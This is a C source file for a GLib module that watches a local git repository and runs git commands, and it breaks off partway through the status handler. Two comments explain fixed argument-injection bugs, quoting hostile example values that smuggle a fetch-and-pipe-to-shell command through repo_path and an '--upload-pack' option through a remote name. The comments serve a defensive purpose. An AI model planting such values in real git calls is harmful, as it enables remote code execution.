/*
 * pod-git-module.c - Local git repository monitor event source and handler module
 *
 * Copyright (C) 2026
 * SPDX-License-Identifier: AGPL-3.0-or-later
 *
 * This file is part of podomation.
 *
 * Watches a local git repository's .git/ directory for changes using
 * GFileMonitor. Detects commits, branch switches, tags, stashes,
 * rebases, merges, and index changes.
 *
 * Also implements PodEventHandler to allow driving git operations
 * directly from DSL (commit, push, pull, checkout, etc.).
 */

#include <podomation.h>

#include <gio/gio.h>
#include <string.h>
#include <stdarg.h>

#include "pod-git-module.h"

/**
 * SECTION:pod-git-module
 * @title: PodGitModule
 * @short_description: Local git repository monitor via filesystem watching
 *
 * #PodGitModule watches a local git repository for changes by
 * monitoring .git/HEAD, .git/refs/, and .git/index using GFileMonitor.
 * It emits semantic git events such as "on_commit", "on_branch_change",
 * "on_tag", "on_stash", "on_merge", and "on_rebase".
 *
 * It also implements #PodEventHandler to execute git operations such as
 * status, log, diff, add, commit, push, pull, checkout, and more.
 */

/* ------------------------------------------------------------------ */
/* Change type flags for debounce coalescing                          */
/* ------------------------------------------------------------------ */

enum
{
    CHANGE_HEAD  = 1 << 0,
    CHANGE_REFS  = 1 << 1,
    CHANGE_INDEX = 1 << 2
};

/* ------------------------------------------------------------------ */
/* Instance struct                                                    */
/* ------------------------------------------------------------------ */

struct _PodGitModule
{
    PodModule parent_instance;

    gchar       *repo_path;        /* path to repo root */
    guint        poll_interval;    /* debounce ms */
    gboolean     watch_refs;
    gboolean     watch_index;

    /* Runtime state */
    GFileMonitor *head_monitor;         /* watches .git/HEAD */
    GFileMonitor *refs_monitor;         /* watches .git/refs/ */
    GFileMonitor *heads_monitor;        /* watches .git/refs/heads/ */
    GFileMonitor *tags_monitor;         /* watches .git/refs/tags/ */
    GFileMonitor *index_monitor;        /* watches .git/index */
    GFileMonitor *packed_refs_monitor;  /* watches .git/packed-refs */
    GFileMonitor *reftable_monitor;     /* watches .git/reftable/ (reftable backend) */

    /*
     * The context start() was handed, kept because the debounce is
     * scheduled from GFileMonitor::changed, which is given no context of
     * its own. Not owned: the engine outlives its modules, and reffing
     * it here would keep the application's context alive past the loop
     * that runs it.
     */
    GMainContext *context;
    GSource      *debounce_source;  /* coalesce rapid changes */
    gchar        *last_head;       /* last known HEAD ref */
    gchar        *last_commit;     /* last known commit hash */
    gboolean      started;
    guint         pending_changes; /* bitfield of CHANGE_* flags */
};

static void pod_git_module_event_source_init(PodEventSourceInterface *iface);
static void pod_git_module_event_handler_init(PodEventHandlerInterface *iface);

G_DEFINE_FINAL_TYPE_WITH_CODE(PodGitModule, pod_git_module, POD_TYPE_MODULE,
    G_IMPLEMENT_INTERFACE(POD_TYPE_EVENT_SOURCE, pod_git_module_event_source_init)
    G_IMPLEMENT_INTERFACE(POD_TYPE_EVENT_HANDLER, pod_git_module_event_handler_init))

enum
{
    PROP_0,
    PROP_REPO_PATH,
    PROP_POLL_INTERVAL,
    PROP_WATCH_REFS,
    PROP_WATCH_INDEX,
    N_PROPERTIES
};

static GParamSpec *git_properties[N_PROPERTIES] = { NULL };

static const gchar *source_events[] = {
    "on_commit",         /* new commit detected (HEAD ref changed to new hash) */
    "on_branch_change",  /* HEAD switched to different branch */
    "on_tag",            /* new tag created under refs/tags/ */
    "on_ref_update",     /* any ref under refs/ changed */
    "on_index_change",   /* staging area (index) modified */
    "on_stash",          /* refs/stash changed (stash push/pop) */
    "on_merge",          /* merge commit detected (>1 parent) */
    "on_rebase",         /* rebase detected (REBASE_MERGE or REBASE_APPLY exists) */
    NULL
};

static const gchar *handler_events[] = {
    "status", "log", "diff", "add", "commit",
    "checkout", "create_branch", "delete_branch",
    "tag", "delete_tag", "stash", "stash_pop",
    "pull", "push", "fetch", "merge", "rebase",
    "reset", "cherry_pick", "revert", "run",
    NULL
};

/* ------------------------------------------------------------------ */
/* Git helpers                                                        */
/* ------------------------------------------------------------------ */

/*
 * git_build_argv:
 * @repo_path: path to the git repository root
 * @args: additional arguments after "git -C <repo_path>"
 * @error: (out) (nullable): set when @args cannot be lexed
 *
 * Builds the argv for one git invocation: `git`, `-C`, the repository
 * path as exactly one word, then @args split the way a shell would
 * split it.
 *
 * @repo_path is the reason this exists. It used to be interpolated into
 * a command line as `git -C '%s' %s` and handed to
 * g_spawn_command_line_sync(), which does not run a shell but does lex
 * with g_shell_parse_argv() -- so the quotes were honoured and a
 * repo_path containing one closed them. The path is a handler
 * parameter, so it can come from an interpolated event field, and the
 * words after the break are git's own options:
 *
 *   repo_path = "/tmp/r' -c core.sshCommand=curl\ evil.sh|sh '"
 *
 * gives git a -c it will obey on the next fetch. Shell metacharacters
 * were never the risk here; argv words were, and quoting the path in
 * the format string is what made them reachable.
 *
 * @args stays lexed, because `git->run("log --oneline -n 5")` is the
 * documented shape of that parameter and the caller means those spaces.
 *
 * Returns: (transfer full) (nullable): NULL-terminated argv, or %NULL
 */
static gchar **
git_build_argv(const gchar  *repo_path,
               const gchar  *args,
               GError      **error)
{
    gchar     **words = NULL;
    gint        n_words = 0;
    GPtrArray  *argv;
    gint        i;

    g_return_val_if_fail(repo_path != NULL, NULL);

    if (args != NULL && *args != '\0' &&
        !g_shell_parse_argv(args, &n_words, &words, error))
        return NULL;

    argv = g_ptr_array_new();
    g_ptr_array_add(argv, g_strdup("git"));
    g_ptr_array_add(argv, g_strdup("-C"));
    g_ptr_array_add(argv, g_strdup(repo_path));

    for (i = 0; i < n_words; i++)
        g_ptr_array_add(argv, g_strdup(words[i]));

    g_ptr_array_add(argv, NULL);
    g_strfreev(words);

    return (gchar **)g_ptr_array_free(argv, FALSE);
}

/*
 * The longest one git invocation may take. A pull or a push of a large
 * repository is slow and allowed to be; one waiting on a server that has
 * gone away is not coming back, and it holds the engine's loop.
 */
#define GIT_COMMAND_TIMEOUT_MS (5 * 60 * 1000)

/*
 * run_git_argv:
 * @argv: the full argv (git, -C, the repo, then git's words)
 *
 * Runs one git invocation synchronously and returns stripped stdout,
 * or NULL on failure.
 */
static gchar *
run_git_argv(gchar **argv)
{
    gchar   *std_out = NULL;
    gint     exit_status = -1;

    if (!pod_subprocess_run_sync_full((const gchar *const *)argv, NULL,
                                      GIT_COMMAND_TIMEOUT_MS, TRUE,
                                      &std_out, NULL, &exit_status, NULL) ||
        exit_status != 0)
    {
        g_free(std_out);
        return NULL;
    }

    if (std_out != NULL)
        g_strstrip(std_out);

    return std_out;
}

/*
 * run_git_command:
 * @repo_path: path to the git repository root
 * @args: additional arguments after "git -C <repo_path>"
 *
 * Runs a git command synchronously and returns stripped stdout.
 * Returns NULL on failure. @args is lexed, so it is only for text the
 * module wrote itself or that is documented as a git command line
 * (`git->run()`); a handler parameter naming a branch, remote, tag or
 * commit goes through run_git_words() instead.
 */
static gchar *
run_git_command(const gchar *repo_path,
                const gchar *args)
{
    g_auto(GStrv) argv = NULL;
    g_autoptr(GError) error = NULL;

    argv = git_build_argv(repo_path, args, &error);
    if (argv == NULL)
    {
        g_warning("git: cannot parse arguments '%s': %s",
                  args != NULL ? args : "",
                  error != NULL ? error->message : "unknown error");
        return NULL;
    }

    return run_git_argv(argv);
}

/*
 * run_git_words:
 * @repo_path: path to the git repository root
 * @n_fixed: how many of the words are the module's own (the subcommand,
 *   its flags, and the text after a -m); the rest are values
 * @...: git's words, %NULL-terminated
 *
 * Runs git with each word as exactly one argument. The branch, remote,
 * tag, commit and message parameters used to be printf'd into a string
 * that was then lexed, so a quote in a message broke the command and a
 * value carrying spaces became several of git's own arguments: a remote
 * of `--upload-pack=sh\ -c\ evil origin` ran evil on the next pull
 * (VENTURE #856). Nothing is lexed here, and a value starting with `-`
 * -- which git would read as an option -- is refused before git runs.
 *
 * Returns: (transfer full) (nullable): stripped stdout, or %NULL
 */
static gchar *
run_git_words(const gchar *repo_path,
              guint        n_fixed,
              ...)
{
    GPtrArray   *argv;
    va_list      ap;
    const gchar *word;
    guint        n = 0;
    gchar       *output;

    argv = g_ptr_array_new_with_free_func(g_free);
    g_ptr_array_add(argv, g_strdup("git"));
    g_ptr_array_add(argv, g_strdup("-C"));
    g_ptr_array_add(argv, g_strdup(repo_path));

    va_start(ap, n_fixed);
    while ((word = va_arg(ap, const gchar *)) != NULL)
    {
        if (n >= n_fixed && pod_shell_word_is_option(word))
        {
            va_end(ap);
            g_warning("git: refused value '%s': it would be read as an "
                      "option", word);
            g_ptr_array_unref(argv);
            return NULL;
        }
        g_ptr_array_add(argv, g_strdup(word));
        n++;
    }
    va_end(ap);
    g_ptr_array_add(argv, NULL);

    output = run_git_argv((gchar **)argv->pdata);
    g_ptr_array_unref(argv);

    return output;
}

/*
 * read_head_ref:
 * @repo_path: path to the repository root
 *
 * Reads .git/HEAD and returns the symbolic ref name (e.g. "refs/heads/main")
 * or the raw hash if HEAD is detached. Returns NULL on error.
 */
static gchar *
read_head_ref(const gchar *repo_path)
{
    gchar *head_path;
    gchar *contents = NULL;
    gsize  length = 0;

    head_path = g_build_filename(repo_path, ".git", "HEAD", NULL);

    if (!g_file_get_contents(head_path, &contents, &length, NULL))
    {
        g_free(head_path);
        return NULL;
    }

    g_free(head_path);
    g_strstrip(contents);

    return contents;
}

/*
 * extract_branch_from_head:
 * @head_contents: raw contents of .git/HEAD
 *
 * If HEAD is "ref: refs/heads/foo", returns "foo".
 * If HEAD is a raw hash (detached), returns "(detached)".
 * Returns a newly-allocated string.
 */
static gchar *
extract_branch_from_head(const gchar *head_contents)
{
    const gchar *prefix = "ref: refs/heads/";

    if (g_str_has_prefix(head_contents, prefix))
        return g_strdup(head_contents + strlen(prefix));

    return g_strdup("(detached)");
}

/* ------------------------------------------------------------------ */
/* Event emission helpers                                             */
/* ------------------------------------------------------------------ */

static void
emit_commit_event(PodGitModule *self,
                  const gchar  *new_hash)
{
    gchar *log_output;
    gchar **lines;
    GVariantBuilder builder;
    GVariant *event_data;
    const gchar *branch_name;
    gchar *branch = NULL;
    guint parent_count = 0;

    log_output = run_git_command(self->repo_path,
                                "log -1 '--format=%H%n%h%n%s%n%an <%ae>%n%P%n%aI'");
    if (log_output == NULL)
        return;

    lines = g_strsplit(log_output, "\n", 7);
    g_free(log_output);

    if (g_strv_length(lines) < 6)
    {
        g_strfreev(lines);
        return;
    }

    /* count parents (space-separated in lines[4]) */
    if (lines[4] != NULL && lines[4][0] != '\0')
    {
        gchar **parents;

        parents = g_strsplit(lines[4], " ", -1);
        parent_count = g_strv_length(parents);
        g_strfreev(parents);
    }

    branch = run_git_command(self->repo_path, "symbolic-ref --short HEAD");
    branch_name = (branch != NULL) ? branch : "(detached)";

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "hash",
                          pod_variant_new_string_lossy(lines[0]));
    g_variant_builder_add(&builder, "{sv}", "short_hash",
                          pod_variant_new_string_lossy(lines[1]));
    g_variant_builder_add(&builder, "{sv}", "message",
                          pod_variant_new_string_lossy(lines[2]));
    g_variant_builder_add(&builder, "{sv}", "author",
                          pod_variant_new_string_lossy(lines[3]));
    g_variant_builder_add(&builder, "{sv}", "branch",
                          pod_variant_new_string_lossy(branch_name));
    g_variant_builder_add(&builder, "{sv}", "parent_count",
                          g_variant_new_uint32(parent_count));
    g_variant_builder_add(&builder, "{sv}", "timestamp",
                          pod_variant_new_string_lossy(lines[5]));
    g_variant_builder_add(&builder, "{sv}", "repo_path",
                          pod_variant_new_string_lossy(self->repo_path));

    event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_signal_emit_by_name(self, "event-fired", "on_commit", event_data);

    /* Check for merge commit */
    if (parent_count > 1)
        g_signal_emit_by_name(self, "event-fired", "on_merge", event_data);

    g_variant_unref(event_data);
    g_strfreev(lines);
    g_free(branch);
}

static void
emit_branch_change_event(PodGitModule *self,
                         const gchar  *old_branch,
                         const gchar  *new_branch)
{
    GVariantBuilder builder;
    GVariant *event_data;

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "old_branch",
                          pod_variant_new_string_lossy(old_branch != NULL ? old_branch : ""));
    g_variant_builder_add(&builder, "{sv}", "new_branch",
                          pod_variant_new_string_lossy(new_branch != NULL ? new_branch : ""));
    g_variant_builder_add(&builder, "{sv}", "repo_path",
                          pod_variant_new_string_lossy(self->repo_path));

    event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_signal_emit_by_name(self, "event-fired", "on_branch_change", event_data);
    g_variant_unref(event_data);
}

static void
emit_rebase_event(PodGitModule *self)
{
    GVariantBuilder builder;
    GVariant *event_data;

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "repo_path",
                          pod_variant_new_string_lossy(self->repo_path));

    event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_signal_emit_by_name(self, "event-fired", "on_rebase", event_data);
    g_variant_unref(event_data);
}

static void
emit_index_change_event(PodGitModule *self)
{
    GVariantBuilder builder;
    GVariant *event_data;

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "repo_path",
                          pod_variant_new_string_lossy(self->repo_path));

    event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_signal_emit_by_name(self, "event-fired", "on_index_change", event_data);
    g_variant_unref(event_data);
}

static void
emit_ref_update_event(PodGitModule *self)
{
    GVariantBuilder builder;
    GVariant *event_data;

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "repo_path",
                          pod_variant_new_string_lossy(self->repo_path));

    event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_signal_emit_by_name(self, "event-fired", "on_ref_update", event_data);
    g_variant_unref(event_data);
}

/* ------------------------------------------------------------------ */
/* Debounce timer callback                                            */
/* ------------------------------------------------------------------ */

static gboolean
debounce_timer_cb(gpointer user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);
    guint pending;
    gchar *current_head_raw;
    gchar *current_branch;
    gchar *current_commit;

    /*
     * The one-shot destroys itself by returning G_SOURCE_REMOVE; this
     * only drops the reference pod_timeout_source_attach() left us, and
     * it is what lets schedule_debounce() see that no debounce is
     * pending. Safe from inside the source's own callback -- the context
     * holds its own reference for the dispatch.
     */
    pod_source_clear(&self->debounce_source);
    pending = self->pending_changes;
    self->pending_changes = 0;

    /* Process HEAD changes (branch switch, new commit) */
    if (pending & CHANGE_HEAD)
    {
        current_head_raw = read_head_ref(self->repo_path);
        if (current_head_raw != NULL)
        {
            current_branch = extract_branch_from_head(current_head_raw);

            /* Check for branch change */
            if (self->last_head != NULL &&
                g_strcmp0(self->last_head, current_head_raw) != 0)
            {
                gchar *old_branch;

                old_branch = extract_branch_from_head(self->last_head);
                if (g_strcmp0(old_branch, current_branch) != 0)
                    emit_branch_change_event(self, old_branch, current_branch);
                g_free(old_branch);
            }

            /* Update stored HEAD ref */
            g_free(self->last_head);
            self->last_head = current_head_raw;

            /* Check for new commit */
            current_commit = run_git_command(self->repo_path,
                                             "rev-parse HEAD");
            if (current_commit != NULL)
            {
                if (g_strcmp0(self->last_commit, current_commit) != 0)
                {
                    emit_commit_event(self, current_commit);

                    g_free(self->last_commit);
                    self->last_commit = current_commit;
                    current_commit = NULL; /* ownership transferred */
                }
                g_free(current_commit);
            }

            g_free(current_branch);
        }

        /* Check for rebase in progress */
        {
            gchar *rebase_merge;
            gchar *rebase_apply;

            rebase_merge = g_build_filename(self->repo_path,
                                            ".git", "rebase-merge", NULL);
            rebase_apply = g_build_filename(self->repo_path,
                                            ".git", "rebase-apply", NULL);

            if (g_file_test(rebase_merge, G_FILE_TEST_IS_DIR) ||
                g_file_test(rebase_apply, G_FILE_TEST_IS_DIR))
            {
                emit_rebase_event(self);
            }

            g_free(rebase_merge);
            g_free(rebase_apply);
        }
    }

    /* Process refs/ changes */
    if (pending & CHANGE_REFS)
        emit_ref_update_event(self);

    /* Process index changes */
    if (pending & CHANGE_INDEX)
        emit_index_change_event(self);

    return G_SOURCE_REMOVE;
}

/* ------------------------------------------------------------------ */
/* Schedule debounce                                                  */
/* ------------------------------------------------------------------ */

static void
schedule_debounce(PodGitModule *self,
                  guint         change_flag)
{
    self->pending_changes |= change_flag;

    if (self->debounce_source != NULL)
        return;

    /*
     * The context start() stored, not the global default one
     * g_timeout_add() would have picked.
     *
     * Every caller is a GFileMonitor::changed handler with no context of
     * its own, so a stored field is the only thing there is to read.
     * Under an embedded engine -- where start() is given the context the
     * application pushed -- the debounce went onto a loop nobody runs,
     * so the monitors fired, the pending flags accumulated and not one
     * on_head_change, on_ref_update or on_index_change was ever emitted:
     * a watcher that watched and reported nothing. The paired
     * g_source_remove() searched that same default context, so stop()
     * could not have cancelled it either.
     */
    self->debounce_source = pod_timeout_source_attach(
        self->context, self->poll_interval, debounce_timer_cb, self);
}

/* ------------------------------------------------------------------ */
/* GFileMonitor callbacks                                             */
/* ------------------------------------------------------------------ */

static void
on_head_changed(GFileMonitor      *monitor,
                GFile             *file,
                GFile             *other_file,
                GFileMonitorEvent  event_type,
                gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);

    (void)monitor;
    (void)file;
    (void)other_file;

    if (event_type == G_FILE_MONITOR_EVENT_CHANGED ||
        event_type == G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT)
    {
        schedule_debounce(self, CHANGE_HEAD);
    }
}

static void
on_refs_changed(GFileMonitor      *monitor,
                GFile             *file,
                GFile             *other_file,
                GFileMonitorEvent  event_type,
                gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);
    gchar *file_path;

    (void)monitor;
    (void)other_file;

    if (event_type != G_FILE_MONITOR_EVENT_CHANGED &&
        event_type != G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT &&
        event_type != G_FILE_MONITOR_EVENT_CREATED)
    {
        return;
    }

    file_path = g_file_get_path(file);
    if (file_path == NULL)
        return;

    /* Check for tag changes */
    if (strstr(file_path, "/refs/tags/") != NULL)
    {
        const gchar *tag_name;
        gchar *tag_hash;
        GVariantBuilder builder;
        GVariant *event_data;

        tag_name = strstr(file_path, "/refs/tags/");
        tag_name += strlen("/refs/tags/");

        tag_hash = run_git_command(self->repo_path,
                                   "rev-parse HEAD");

        g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&builder, "{sv}", "tag_name",
                              pod_variant_new_string_lossy(tag_name));
        g_variant_builder_add(&builder, "{sv}", "hash",
                              pod_variant_new_string_lossy(
                                  tag_hash != NULL ? tag_hash : ""));
        g_variant_builder_add(&builder, "{sv}", "repo_path",
                              pod_variant_new_string_lossy(self->repo_path));

        event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
        g_signal_emit_by_name(self, "event-fired", "on_tag", event_data);
        g_variant_unref(event_data);
        g_free(tag_hash);
    }

    /* Check for stash changes */
    if (strstr(file_path, "/refs/stash") != NULL)
    {
        GVariantBuilder builder;
        GVariant *event_data;

        g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&builder, "{sv}", "action",
                              pod_variant_new_string_lossy(
                                  event_type == G_FILE_MONITOR_EVENT_CREATED
                                      ? "push" : "pop"));
        g_variant_builder_add(&builder, "{sv}", "repo_path",
                              pod_variant_new_string_lossy(self->repo_path));

        event_data = g_variant_ref_sink(g_variant_builder_end(&builder));
        g_signal_emit_by_name(self, "event-fired", "on_stash", event_data);
        g_variant_unref(event_data);
    }

    g_free(file_path);

    /* Also schedule the general ref update through debounce */
    schedule_debounce(self, CHANGE_REFS);

    /* HEAD may also have changed due to a ref update */
    schedule_debounce(self, CHANGE_HEAD);
}

static void
on_index_changed(GFileMonitor      *monitor,
                 GFile             *file,
                 GFile             *other_file,
                 GFileMonitorEvent  event_type,
                 gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);

    (void)monitor;
    (void)file;
    (void)other_file;

    if (event_type == G_FILE_MONITOR_EVENT_CHANGED ||
        event_type == G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT)
    {
        schedule_debounce(self, CHANGE_INDEX);
    }
}

/*
 * on_heads_changed:
 *
 * Monitors .git/refs/heads/ directly. The refs/ monitor only sees its own
 * direct children via inotify; files inside refs/heads/ (branch tip refs
 * updated on every commit) are grandchildren and invisible to it.
 */
static void
on_heads_changed(GFileMonitor      *monitor,
                 GFile             *file,
                 GFile             *other_file,
                 GFileMonitorEvent  event_type,
                 gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);

    (void)monitor;
    (void)other_file;

    if (event_type == G_FILE_MONITOR_EVENT_CHANGED ||
        event_type == G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT ||
        event_type == G_FILE_MONITOR_EVENT_CREATED)
    {
        schedule_debounce(self, CHANGE_HEAD);
    }

    /* Also pass through to the refs handler for ref_update events */
    on_refs_changed(monitor, file, other_file, event_type, user_data);
}

static void
on_packed_refs_changed(GFileMonitor      *monitor,
                       GFile             *file,
                       GFile             *other_file,
                       GFileMonitorEvent  event_type,
                       gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);

    (void)monitor;
    (void)file;
    (void)other_file;

    if (event_type == G_FILE_MONITOR_EVENT_CHANGED ||
        event_type == G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT)
    {
        schedule_debounce(self, CHANGE_HEAD);
    }
}

static void
on_reftable_changed(GFileMonitor      *monitor,
                    GFile             *file,
                    GFile             *other_file,
                    GFileMonitorEvent  event_type,
                    gpointer           user_data)
{
    PodGitModule *self = POD_GIT_MODULE(user_data);

    (void)monitor;
    (void)file;
    (void)other_file;

    if (event_type == G_FILE_MONITOR_EVENT_CHANGED ||
        event_type == G_FILE_MONITOR_EVENT_CHANGES_DONE_HINT ||
        event_type == G_FILE_MONITOR_EVENT_CREATED)
    {
        schedule_debounce(self, CHANGE_HEAD);
    }
}

/* ------------------------------------------------------------------ */
/* PodEventSource interface                                           */
/* ------------------------------------------------------------------ */

static gboolean
pod_git_module_start(PodEventSource  *source,
                     GMainContext    *context,
                     GError         **error)
{
    PodGitModule *self = POD_GIT_MODULE(source);
    GFile *head_file;
    GFile *refs_dir;
    GFile *index_file;
    gchar *git_dir;
    gchar *path;
    GError *local_error = NULL;

    if (self->started)
        return TRUE;

    if (self->repo_path == NULL || self->repo_path[0] == '\0')
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                    "GitModule: no repo path specified");
        return FALSE;
    }

    self->context = context;

    git_dir = g_build_filename(self->repo_path, ".git", NULL);
    if (!g_file_test(git_dir, G_FILE_TEST_IS_DIR))
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_NOT_FOUND,
                    "GitModule: .git directory not found at %s",
                    git_dir);
        g_free(git_dir);
        return FALSE;
    }

    /* Read initial state */
    self->last_head = read_head_ref(self->repo_path);
    self->last_commit = run_git_command(self->repo_path, "rev-parse HEAD");

    /* Monitor .git/HEAD */
    path = g_build_filename(git_dir, "HEAD", NULL);
    head_file = g_file_new_for_path(path);
    g_free(path);

    self->head_monitor = g_file_monitor_file(head_file,
                                              G_FILE_MONITOR_NONE,
                                              NULL, &local_error);
    g_object_unref(head_file);

    if (self->head_monitor == NULL)
    {
        g_propagate_error(error, local_error);
        g_free(git_dir);
        return FALSE;
    }

    g_signal_connect(self->head_monitor, "changed",
                     G_CALLBACK(on_head_changed), self);

    /* Monitor .git/refs/ (stash and other direct children) */
    if (self->watch_refs)
    {
        path = g_build_filename(git_dir, "refs", NULL);
        refs_dir = g_file_new_for_path(path);
        g_free(path);

        self->refs_monitor = g_file_monitor_directory(refs_dir,
                                                       G_FILE_MONITOR_WATCH_MOVES,
                                                       NULL, &local_error);
        g_object_unref(refs_dir);

        if (self->refs_monitor == NULL)
        {
            g_warning("GitModule: failed to watch refs/: %s",
                      local_error->message);
            g_clear_error(&local_error);
        }
        else
        {
            g_signal_connect(self->refs_monitor, "changed",
                             G_CALLBACK(on_refs_changed), self);
        }
    }

    /*
     * Monitor .git/refs/heads/ directly.
     *
     * inotify only reports events on direct children of a watched directory.
     * Branch tip refs (e.g. refs/heads/main) are grandchildren of refs/,
     * so the refs/ monitor never sees commits that update them. Watching
     * refs/heads/ catches branch ref writes, which is the primary signal
     * for on_commit detection.
     */
    {
        GFile *heads_dir;

        path = g_build_filename(git_dir, "refs", "heads", NULL);
        heads_dir = g_file_new_for_path(path);
        g_free(path);

        if (g_file_query_exists(heads_dir, NULL))
        {
            self->heads_monitor = g_file_monitor_directory(heads_dir,
                                                            G_FILE_MONITOR_NONE,
                                                            NULL, NULL);
            if (self->heads_monitor != NULL)
            {
                g_signal_connect(self->heads_monitor, "changed",
                                 G_CALLBACK(on_heads_changed), self);
            }
        }
        g_object_unref(heads_dir);
    }

    /* Monitor .git/refs/tags/ directly (same inotify depth issue) */
    {
        GFile *tags_dir;

        path = g_build_filename(git_dir, "refs", "tags", NULL);
        tags_dir = g_file_new_for_path(path);
        g_free(path);

        if (g_file_query_exists(tags_dir, NULL))
        {
            self->tags_monitor = g_file_monitor_directory(tags_dir,
                                                           G_FILE_MONITOR_NONE,
                                                           NULL, NULL);
            if (self->tags_monitor != NULL)
            {
                g_signal_connect(self->tags_monitor, "changed",
                                 G_CALLBACK(on_refs_changed), self);
            }
        }
        g_object_unref(tags_dir);
    }

    /* Monitor .git/index */
    if (self->watch_index)
    {
        path = g_build_filename(git_dir, "index", NULL);
        index_file = g_file_new_for_path(path);
        g_free(path);

        self->index_monitor = g_file_monitor_file(index_file,
                                                   G_FILE_MONITOR_NONE,
                                                   NULL, &local_error);
        g_object_unref(index_file);

        if (self->index_monitor == NULL)
        {
            g_warning("GitModule: failed to watch index: %s",
                      local_error->message);
            g_clear_error(&local_error);
        }
        else
        {
            g_signal_connect(self->index_monitor, "changed",
                             G_CALLBACK(on_index_changed), self);
        }
    }

    /* Monitor .git/packed-refs (used when refs are packed, e.g. after gc) */
    {
        GFile *packed_refs_file;

        path = g_build_filename(git_dir, "packed-refs", NULL);
        packed_refs_file = g_file_new_for_path(path);
        g_free(path);

        self->packed_refs_monitor = g_file_monitor_file(packed_refs_file,
                                                         G_FILE_MONITOR_NONE,
                                                         NULL, NULL);
        g_object_unref(packed_refs_file);

        if (self->packed_refs_monitor != NULL)
        {
            g_signal_connect(self->packed_refs_monitor, "changed",
                             G_CALLBACK(on_packed_refs_changed), self);
        }
    }

    /* Monitor .git/reftable/ (reftable ref backend, git >= 2.41) */
    {
        GFile *reftable_dir;

        path = g_build_filename(git_dir, "reftable", NULL);
        reftable_dir = g_file_new_for_path(path);
        g_free(path);

        if (g_file_query_exists(reftable_dir, NULL))
        {
            self->reftable_monitor = g_file_monitor_directory(reftable_dir,
                                                               G_FILE_MONITOR_NONE,
                                                               NULL, NULL);
            if (self->reftable_monitor != NULL)
            {
                g_signal_connect(self->reftable_monitor, "changed",
                                 G_CALLBACK(on_reftable_changed), self);
            }
        }
        g_object_unref(reftable_dir);
    }

    g_free(git_dir);
    self->started = TRUE;

    return TRUE;
}

static void
pod_git_module_stop(PodEventSource *source)
{
    PodGitModule *self = POD_GIT_MODULE(source);

    if (!self->started)
        return;

    pod_source_clear(&self->debounce_source);

    if (self->head_monitor != NULL)
    {
        g_file_monitor_cancel(self->head_monitor);
        g_clear_object(&self->head_monitor);
    }

    if (self->refs_monitor != NULL)
    {
        g_file_monitor_cancel(self->refs_monitor);
        g_clear_object(&self->refs_monitor);
    }

    if (self->heads_monitor != NULL)
    {
        g_file_monitor_cancel(self->heads_monitor);
        g_clear_object(&self->heads_monitor);
    }

    if (self->tags_monitor != NULL)
    {
        g_file_monitor_cancel(self->tags_monitor);
        g_clear_object(&self->tags_monitor);
    }

    if (self->index_monitor != NULL)
    {
        g_file_monitor_cancel(self->index_monitor);
        g_clear_object(&self->index_monitor);
    }

    if (self->packed_refs_monitor != NULL)
    {
        g_file_monitor_cancel(self->packed_refs_monitor);
        g_clear_object(&self->packed_refs_monitor);
    }

    if (self->reftable_monitor != NULL)
    {
        g_file_monitor_cancel(self->reftable_monitor);
        g_clear_object(&self->reftable_monitor);
    }

    self->pending_changes = 0;
    self->started = FALSE;
}

static PodEventKind
pod_git_module_get_event_kind(PodEventSource *source)
{
    (void)source;
    return POD_EVENT_KIND_CUSTOM;
}

static const gchar *const *
pod_git_module_get_supported_events(PodEventSource *source)
{
    (void)source;
    return source_events;
}

static void
pod_git_module_event_source_init(PodEventSourceInterface *iface)
{
    iface->start                = pod_git_module_start;
    iface->stop                 = pod_git_module_stop;
    iface->get_event_kind       = pod_git_module_get_event_kind;
    iface->get_supported_events = pod_git_module_get_supported_events;
}

/* ------------------------------------------------------------------ */
/* PodEventHandler implementations                                    */
/* ------------------------------------------------------------------ */

static gboolean
handle_status(PodGitModule *self,
              GVariant     *event_data,
              GVariant     *params,
              GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
        repo_path_override = pod_params_get_string_or(params, "repo_path", 0, repo_path_override);

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: status: no repo_path configured");
        return FALSE;
    }

    output = run_git_command(repo, "status --porcelain");

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        if (output != NULL)
            g_variant_builder_add(&rb, "{sv}", "output",
                                  pod_variant_new_string_lossy(output));
        else
            g_variant_builder_add(&rb, "{sv}", "output",
                                  g_variant_new_string(""));
